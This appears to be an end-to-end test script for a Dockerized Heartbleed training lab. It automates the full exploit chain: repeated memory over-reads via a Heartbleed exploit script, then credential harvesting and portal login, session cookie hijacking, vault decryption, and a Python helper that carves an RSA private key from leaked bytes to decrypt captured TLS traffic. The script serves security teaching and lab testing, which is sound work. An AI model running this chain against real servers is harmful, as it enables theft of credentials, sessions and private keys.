#!/usr/bin/env bash
# End-to-end level check for the Heartbleed lab.
#
# Assumes the lab is already running (`docker compose up --build -d`). Recovers
# each level's flag purely through the exploit chain — leak -> use -> flag — and
# compares it to the real value the one-shot `secrets-init` wrote into
# shared/secrets.env. This is a RUNTIME test: `docker compose build` alone (the
# `build` workflow) proves the images compile, but only actually playing the
# levels proves they are still solvable.
#
# Exit status:
#   0  core levels 1-3 all solved
#   1  any core level failed
# Level 4 is a bonus: its result is reported (and written to the result file)
# but does NOT affect the exit status.
set -uo pipefail

PORTAL_URL="${PORTAL_URL:-http://localhost:8090}"
BATCHES="${E2E_BATCHES:-6}"            # leak rounds; each is one attacker container
PER="${E2E_LEAKS_PER_BATCH:-30}"       # over-reads per round
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$ROOT"

# Keep scratch under the repo root: a bind mount for the attacker container must
# live on a host path the Docker VM shares (colima shares the home dir but not
# /tmp), and this works the same on CI and on a developer's machine.
WORK="$ROOT/.e2e-work"
RESULT="${E2E_RESULT:-$ROOT/e2e-result.env}"
rm -rf "$WORK"; mkdir -p "$WORK"
trap 'rm -rf "$WORK"' EXIT

real() { grep -E "^[[:space:]]*$1=" shared/secrets.env 2>/dev/null | tail -1 | cut -d= -f2- | tr -d '"'\'' '; }
R1=$(real LAB_FLAG); R2=$(real LAB_FLAG_L2); R3=$(real LAB_FLAG_L3); R4=$(real LAB_FLAG_L4)
if [ -z "$R1$R2$R3$R4" ]; then
  echo "shared/secrets.env has no flags — is the lab up (secrets-init run)?" >&2
  exit 1
fi

L1=FAIL; L2=FAIL; L3=FAIL; L4=FAIL
F1=; F2=; F3=; F4=

# The portal publishes the level-3 ciphertext and the level-4 capture.
curl -fsS "$PORTAL_URL/flag3.enc"  -o "$WORK/flag3.enc"  2>/dev/null || true
curl -fsS "$PORTAL_URL/flag4.pcap" -o "$WORK/flag4.pcap" 2>/dev/null || true

# Carve a PKCS#1 private key out of a raw leak, but only when the whole key is
# present (length not truncated by the end of the over-read).
cat > "$WORK/carve.py" <<'PY'
import base64, sys, textwrap
b = open(sys.argv[1], 'rb').read()
i = 0
while True:
    j = b.find(b'\x30\x82', i)
    if j < 0:
        sys.exit(1)
    if b[j+4:j+7] == b'\x02\x01\x00':          # SEQUENCE then INTEGER version 0
        n = b[j+2]*256 + b[j+3]
        end = j + 4 + n
        if end <= len(b):
            der = b[j:end]
            b64 = '\n'.join(textwrap.wrap(base64.b64encode(der).decode(), 64))
            open(sys.argv[2], 'w').write(
                '-----BEGIN RSA PRIVATE KEY-----\n'+b64+'\n-----END RSA PRIVATE KEY-----\n')
            sys.exit(0)
    i = j + 1
PY

: > "$WORK/sessions"; : > "$WORK/vaults"; CU=; CP=

for batch in $(seq 1 "$BATCHES"); do
  [ "$L1" = PASS ] && [ "$L2" = PASS ] && [ "$L3" = PASS ] && [ "$L4" = PASS ] && break
  # One attacker container performs PER independent over-reads into numbered
  # files. Heartbleed leaks are probabilistic, so several rounds are needed
  # before a single over-read happens to hold the whole private key (level 4).
  docker compose run --rm -T -v "$WORK:/out" attacker sh -c \
    "for k in \$(seq 1 $PER); do python3 heartbleedExploit.py vulnerable --raw 2>/dev/null > /out/leak_\$k.bin; done" \
    >/dev/null 2>&1 || true

  for k in $(seq 1 "$PER"); do
    f="$WORK/leak_$k.bin"; [ -s "$f" ] || continue

    # Level 1: leaked credentials -> portal login -> flag.
    if [ "$L1" != PASS ]; then
      [ -z "$CU" ] && CU=$(grep -aoE '[?&]user=[A-Za-z0-9._@-]+' "$f" | head -1 | cut -d= -f2)
      [ -z "$CP" ] && CP=$(grep -aoE '[?&]pass=S3cr3t-[A-Za-z0-9]+' "$f" | head -1 | cut -d= -f2)
      if [ -n "$CU" ] && [ -n "$CP" ]; then
        # Keep a cookie jar: a successful login sets a session cookie and
        # redirects to /dashboard (where the flag is). Without the cookie engine
        # curl won't carry that cookie across the -L redirect, so the dashboard
        # wouldn't recognise the session and the flag never appears.
        g=$(curl -fsS -c "$WORK/cj" -b "$WORK/cj" \
              --data-urlencode "username=$CU" --data-urlencode "password=$CP" \
              -L "$PORTAL_URL/login" 2>/dev/null \
              | grep -aoE 'CTF_FLAG\{[^}]*\}' | head -1)
        [ -n "$g" ] && { F1=$g; [ "$g" = "$R1" ] && L1=PASS || L1=MISMATCH; }
      fi
    fi

    # Level 2: leaked live session token -> replay cookie to the dashboard.
    grep -aoE 'session=[0-9a-f]{32}' "$f" | cut -d= -f2 >> "$WORK/sessions" 2>/dev/null || true
    if [ "$L2" != PASS ]; then
      for t in $(sort -u "$WORK/sessions"); do
        g=$(curl -fsS -H "Cookie: session=$t" "$PORTAL_URL/dashboard" 2>/dev/null \
              | grep -aoE 'CTF_FLAG\{[^}]*\}' | head -1)
        [ -n "$g" ] && { F2=$g; [ "$g" = "$R2" ] && L2=PASS || L2=MISMATCH; break; }
      done
    fi

    # Level 3: leaked vault passphrase -> decrypt the published ciphertext.
    grep -aoE 'vault=vault-[0-9a-f]{16}' "$f" | cut -d= -f2 >> "$WORK/vaults" 2>/dev/null || true
    if [ "$L3" != PASS ] && [ -s "$WORK/flag3.enc" ]; then
      for v in $(sort -u "$WORK/vaults"); do
        pt=$(openssl enc -d -aes-256-cbc -md md5 -k "$v" -in "$WORK/flag3.enc" 2>/dev/null \
              | grep -aoE 'CTF_FLAG\{[^}]*\}' | head -1)
        [ -n "$pt" ] && { F3=$pt; [ "$pt" = "$R3" ] && L3=PASS || L3=MISMATCH; break; }
      done
    fi

    # Level 4 (bonus): carve the binary private key -> tshark-decrypt the capture.
    if [ "$L4" != PASS ] && [ -s "$WORK/flag4.pcap" ]; then
      if python3 "$WORK/carve.py" "$f" "$WORK/server.key" >/dev/null 2>&1; then
        uri=$(docker compose run --rm -T -v "$WORK:/data" -w /data attacker \
                tshark -r flag4.pcap -o 'uat:rsa_keys:"server.key",""' \
                -d tcp.port==4434,tls -Y http.request -T fields -e http.request.uri 2>/dev/null | tr -d '\r')
        g=$(printf '%s' "$uri" | grep -aoE 'CTF_FLAG\{[^}]*\}' | head -1)
        [ -n "$g" ] && { F4=$g; [ "$g" = "$R4" ] && L4=PASS || L4=MISMATCH; }
      fi
    fi
  done
  rm -f "$WORK"/leak_*.bin
done

printf '%s\n' "L1=$L1" "L2=$L2" "L3=$L3" "L4=$L4" > "$RESULT"
echo "Level results (flag recovered through the exploit chain, compared to secrets.env):"
echo "  L1  credentials -> login        : $L1  ${F1:+($F1)}"
echo "  L2  session hijack              : $L2  ${F2:+($F2)}"
echo "  L3  vault decrypt               : $L3  ${F3:+($F3)}"
echo "  L4  carve key -> pcap  (bonus)  : $L4  ${F4:+($F4)}"

if [ -n "${GITHUB_STEP_SUMMARY:-}" ]; then
  {
    echo "### Heartbleed lab — end-to-end level check"
    echo ""
    echo "| Level | Result |"
    echo "|-------|--------|"
    echo "| L1 credentials → login | \`$L1\` |"
    echo "| L2 session hijack | \`$L2\` |"
    echo "| L3 vault decrypt | \`$L3\` |"
    echo "| L4 carve key → pcap (bonus) | \`$L4\` |"
  } >> "$GITHUB_STEP_SUMMARY"
fi

if [ "$L1" = PASS ] && [ "$L2" = PASS ] && [ "$L3" = PASS ]; then
  echo "Core levels (1-3) solved."
  exit 0
fi
echo "A core level was not solved — see the table above." >&2
exit 1
